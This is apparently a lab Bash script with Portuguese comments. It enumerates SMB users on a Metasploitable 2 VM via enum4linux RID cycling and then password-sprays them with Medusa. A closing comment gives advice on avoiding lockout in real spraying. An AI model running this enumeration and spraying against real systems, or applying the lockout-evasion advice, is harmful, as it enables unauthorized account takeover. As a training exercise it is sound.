#!/bin/bash
# =====================================================================
# Script: 03-smb-password-spraying.sh
# Objetivo: Enumerar usuários via SMB (RID cycling) e executar
#           password spraying no Metasploitable 2.
# =====================================================================

ALVO="192.168.56.102"
USUARIOS="../wordlists/usuarios.txt"
SENHAS_SPRAY="senha_unica.txt"   # No spraying usa-se 1 ou poucas senhas por vez

echo "[+] Etapa 1 - Varredura da porta SMB (139/445)"
nmap -sV -p 139,445 "$ALVO"

echo "[+] Etapa 2 - Enumeração de usuários via RID cycling (enum4linux)"
enum4linux -U "$ALVO" | tee enum4linux-output.txt

echo "[+] Etapa 3 - Extração dos usuários enumerados para wordlist"
grep -oP "(?<=\[\+\] ).*(?=\(Local User\))" enum4linux-output.txt > usuarios_smb.txt

echo "msfadmin123" > "$SENHAS_SPRAY"

echo "[+] Etapa 4 - Password spraying com o Medusa (1 senha para vários usuários)"
medusa -h "$ALVO" \
       -U usuarios_smb.txt \
       -P "$SENHAS_SPRAY" \
       -M smbnt \
       -t 1

# Observação de boas práticas: no password spraying real,
# usa-se intervalos de tempo entre tentativas (-n) e poucas senhas
# por rodada, justamente para evitar bloqueio de contas por
# excesso de tentativas (lockout).
